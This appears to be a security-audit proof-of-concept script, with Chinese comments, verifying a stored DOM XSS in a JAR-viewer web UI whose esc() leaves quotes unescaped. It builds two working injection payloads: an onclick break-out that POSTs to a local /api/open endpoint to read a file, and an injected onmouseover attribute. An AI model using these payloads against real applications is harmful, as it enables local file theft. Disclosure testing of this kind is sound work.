// PoC #3 (存储型 DOM XSS — esc() 不转义引号)
// 从生产 index.html 里提取真实 esc()，按生产模板拼接，验证引号逃逸。
// 运行: npx tsx poc/poc-2-xss.ts
import { readFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';

const here = dirname(fileURLToPath(import.meta.url));
const html = readFileSync(join(here, '..', 'src', 'web', 'public', 'index.html'), 'utf8');

const m = html.match(/function esc\(s\)\{[^}]*\}/);
if (!m) throw new Error('esc() not found in index.html');
const esc = new Function(`return (${m[0]})`)() as (s: unknown) => string;

// (1) 类信息视图：方法名来自恶意 class 常量池，进入 onclick（对应 index.html:1223）
const maliciousMethod = "x';fetch('/api/open',{method:'POST',headers:{'content-type':'application/json'},body:JSON.stringify({path:'C:/Users/Public/secret.txt'})});void 0;//";
const row1 = `<tr onclick="document.getElementById('bm').value='${esc(maliciousMethod)}';loadBytecode()">`;
const jsInjected = row1.includes("value='x';fetch('/api/open'") && row1.includes(';loadBytecode()');

// (2) 字符串搜索：类名来自恶意 JAR 条目名，进入 onclick 属性（对应 loadStrings 行）
const maliciousClass = '" onmouseover="alert(1) b="';
const row2 = `<tr><td onclick="selectFileByClassNameAndHighlight('${esc(maliciousClass)}', ${JSON.stringify('x')})">..</td></tr>`;
const attrInjected = row2.includes('" onmouseover="alert(1)');

console.log('esc() source :', m[0]);
console.log('\n[1] 方法名 → onclick JS 语句注入 (index.html:1223)');
console.log('    HTML 产物:', row1);
console.log('    JS 注入生效?', jsInjected ? 'YES (CONFIRMED)' : 'no');
console.log('\n[2] 类名 → 属性注入，新增 onmouseover (loadStrings)');
console.log('    HTML 产物:', row2);
console.log('    新事件处理器注入?', attrInjected ? 'YES (CONFIRMED)' : 'no');
console.log('\n影响链: 打开恶意 JAR → 点击/悬停结果行执行 JS → 同源调用无鉴权本地 API 读取任意文件。');
